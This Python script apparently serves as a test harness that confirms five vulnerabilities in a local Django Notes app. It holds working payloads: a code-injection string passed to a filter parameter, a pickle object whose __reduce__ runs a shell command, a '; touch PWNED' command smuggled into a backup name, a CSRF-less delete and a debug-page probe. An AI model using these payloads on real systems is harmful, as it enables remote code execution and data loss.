"""Attack scripts for the Notes app: `uv run python attacks.py <name>`.

name: filter, import, backup, csrf, debug. Each attack uses Django's test client,
cleans up what it made and prints what it got.
"""

import io
import json
import os
import pickle
import sys

import django

os.environ.setdefault("DJANGO_SETTINGS_MODULE", "config.settings")
django.setup()

from django.conf import settings  # noqa: E402

settings.ALLOWED_HOSTS = ["*"]  # the test client's Host is "testserver"

from django.contrib.auth.models import User  # noqa: E402
from django.test import Client  # noqa: E402

from notes.models import Note  # noqa: E402

BASE = settings.BASE_DIR
PWNED = BASE / "PWNED"


def alice_client(**kwargs):
    client = Client(raise_request_exception=False, **kwargs)
    client.login(username="alice", password="alice-pass-2026")
    return client


def pwned_created():
    created = PWNED.exists()
    PWNED.unlink(missing_ok=True)
    return created


def attack_filter():
    client = alice_client()
    client.get("/", {"filter": f"__import__('os').system('touch {PWNED}')"})
    print("filter: attack sent, PWNED created:", pwned_created())
    response = client.get("/", {"filter": "{'title': 'shop'}"})
    print("filter: safe filter works:", response.status_code == 200 and "Shopping list" in response.content.decode())


class Evil:
    def __reduce__(self):
        return (os.system, (f"touch {PWNED}",))


def upload(data):
    file = io.BytesIO(data)
    file.name = "notes.file"
    return file


def attack_import():
    client = alice_client()
    client.post("/notes/import/", {"file": upload(pickle.dumps(Evil()))})
    print("import: attack sent, PWNED created:", pwned_created())
    notes = json.dumps([{"title": "Imported note", "body": "x"}]).encode()
    client.post("/notes/import/", {"file": upload(notes)})
    imported = Note.objects.filter(title="Imported note")
    print("import: JSON import works:", imported.exists())
    imported.delete()


def attack_backup():
    client = alice_client()
    client.post("/notes/backup/", {"name": "x.sqlite3; touch PWNED"})
    print("backup: attack sent, PWNED created:", pwned_created())
    for leftover in (BASE / "backups").glob("x.sqlite3*"):
        leftover.unlink()
    client.post("/notes/backup/", {"name": "today.sqlite3"})
    today = BASE / "backups" / "today.sqlite3"
    print("backup: normal backup works:", today.exists())
    today.unlink(missing_ok=True)


def attack_csrf():
    client = alice_client(enforce_csrf_checks=True)
    victim = Note.objects.create(owner=User.objects.get(username="alice"), title="victim", body="x")
    response = client.post(f"/notes/{victim.pk}/delete/")  # no CSRF token
    print("csrf: note deleted:", not Note.objects.filter(pk=victim.pk).exists(), "status", response.status_code)
    Note.objects.filter(pk=victim.pk).delete()


def attack_debug():
    response = Client(raise_request_exception=False).get("/no-such-page/", secure=True)
    page = response.content.decode()
    print("debug: debug page shown:", "Using the URLconf" in page, "| lists the app's URLs:", "notes/new/" in page)


ATTACKS = {
    "filter": attack_filter,
    "import": attack_import,
    "backup": attack_backup,
    "csrf": attack_csrf,
    "debug": attack_debug,
}

if __name__ == "__main__":
    if len(sys.argv) != 2 or sys.argv[1] not in ATTACKS:
        sys.exit(f"usage: python attacks.py {{{'|'.join(ATTACKS)}}}")
    ATTACKS[sys.argv[1]]()
